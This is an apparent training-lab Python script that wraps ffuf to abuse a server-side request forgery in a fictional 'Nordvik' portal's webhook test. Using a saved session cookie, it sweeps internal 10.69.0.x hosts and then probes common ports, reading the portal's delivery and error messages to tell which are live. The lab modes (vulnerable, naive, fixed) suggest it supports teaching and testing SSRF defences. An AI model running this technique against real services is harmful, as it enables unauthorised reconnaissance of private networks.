#!/usr/bin/python3 -I
"""Map Nordvik's backend network through the portal's webhook test (ssrf-port-scan), with ffuf.

    sweep.py hosts <mode>              10.69.0.1 to 10.69.0.30 on port 80: which hosts answer at all
    sweep.py ports <mode> [<host> ...] 12 common ports on each host: which ones something listens on

Signs nothing in: it sends the session in ~/<mode>.jar (portal-login.py's jar) for /v/ssrf-port-scan/<mode>/.
`hosts` keeps what it found in ~/live-hosts.txt, and `ports` sweeps those hosts unless you name others (the last
number of the address). Prints one `<address>  live` line per hit, sorted, then the count: `3 live`, or `0 live`.

What counts as an answer is what the webhook page says: "Delivered" or "Test event delivered", an empty reply
from a service that is not HTTP, and for `hosts` also curl's "Couldn't connect to server" (the host is there,
the port is closed). A host that is not there times out, and that says nothing.
"""

import base64
import json
import os
import re
import subprocess
import sys

PORTAL = "http://portal:3000/v/ssrf-port-scan/%s/integrations/webhook"
PATH = "/v/ssrf-port-scan/%s/"
HOSTS = "/opt/wordlists/a10-hosts.txt"
PORTS = "/opt/wordlists/a10-ports.txt"
LIVE = os.path.expanduser("~/live-hosts.txt")
ANSWERS = {
    "hosts": r"(?i)delivered|Empty reply|HTTP/0\.9|connect to server",
    "ports": r"(?i)delivered|Empty reply|HTTP/0\.9",
}
USAGE = "usage: sweep.py hosts <mode> | sweep.py ports <mode> [<host> ...]"


def fail(message):
    sys.exit("sweep.py: %s" % message)


def session(mode):
    """The portal session cookie for this lesson and mode from ~/<mode>.jar, as name=value."""
    jar = os.path.expanduser("~/%s.jar" % mode)
    try:
        with open(jar, encoding="utf-8", errors="replace") as f:
            lines = f.read().splitlines()
    except OSError:
        fail("no ~/%s.jar: sign in first with /opt/tools/portal-login.py ssrf-port-scan/%s ..." % (mode, mode))
    for line in lines:
        fields = line.removeprefix("#HttpOnly_").split("\t")
        if len(fields) >= 7 and fields[5] == "nordvik_portal_session" and fields[2].rstrip("/") + "/" == PATH % mode:
            return "nordvik_portal_session=%s" % fields[6].strip()
    fail("~/%s.jar has no session for ssrf-port-scan/%s: sign in first with /opt/tools/portal-login.py" % (mode, mode))


def ffuf(mode, words, endpoint, answers):
    """Runs ffuf against the webhook test; yields each hit's words, decoded."""
    cmd = ["ffuf", "-s", "-json", "-t", "4", "-X", "POST", "-u", PORTAL % mode, "-b", session(mode),
           "-H", "Content-Type: application/x-www-form-urlencoded", "-d", "endpoint=" + endpoint, "-mr", answers]
    for path, word in words:
        cmd += ["-w", "%s:%s" % (path, word)]
    if len(words) > 1:
        cmd += ["-mode", "clusterbomb"]
    run = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
    if run.returncode != 0:
        fail("ffuf failed: %s" % (run.stderr.strip().splitlines() or ["(no message)"])[-1])
    for line in run.stdout.splitlines():
        hit = json.loads(line)["input"]
        yield {k: base64.b64decode(v).decode() for k, v in hit.items() if k != "FFUFHASH"}


def main(argv):
    if len(argv) < 2 or argv[0] not in ANSWERS or argv[1] not in ("vulnerable", "naive", "fixed") or (argv[0] == "hosts" and len(argv) > 2):
        sys.exit(USAGE)
    what, mode, named = argv[0], argv[1], argv[2:]
    if what == "hosts":
        hits = sorted(int(h["HOST"]) for h in ffuf(mode, [(HOSTS, "HOST")], "http://10.69.0.HOST/", ANSWERS["hosts"]))
        with open(LIVE, "w", encoding="utf-8") as f:
            f.write("".join("%d\n" % h for h in hits))
        lines = ["10.69.0.%d  live" % h for h in hits]
    else:
        if named:
            if not all(re.fullmatch(r"[0-9]{1,3}", h) and 1 <= int(h) <= 254 for h in named):
                fail("a host is the last number of a 10.69.0.x address (1 to 254)")
            hosts = named
        else:
            try:
                with open(LIVE, encoding="utf-8") as f:
                    hosts = [h for h in f.read().split() if re.fullmatch(r"[0-9]{1,3}", h)]
            except OSError:
                fail("no ~/live-hosts.txt: run sweep.py hosts <mode> first, or name the hosts")
        listed = os.path.expanduser("~/.sweep-hosts.txt")
        with open(listed, "w", encoding="utf-8") as f:
            f.write("".join("%s\n" % h for h in hosts))
        found = ffuf(mode, [(listed, "HOST"), (PORTS, "PORT")], "http://10.69.0.HOST:PORT/", ANSWERS["ports"]) if hosts else []
        hits = sorted((int(h["HOST"]), int(h["PORT"])) for h in found)
        lines = ["10.69.0.%d:%d  live" % hp for hp in hits]
    for line in lines:
        print(line)
    print("%d live" % len(lines))


if __name__ == "__main__":
    main(sys.argv[1:])
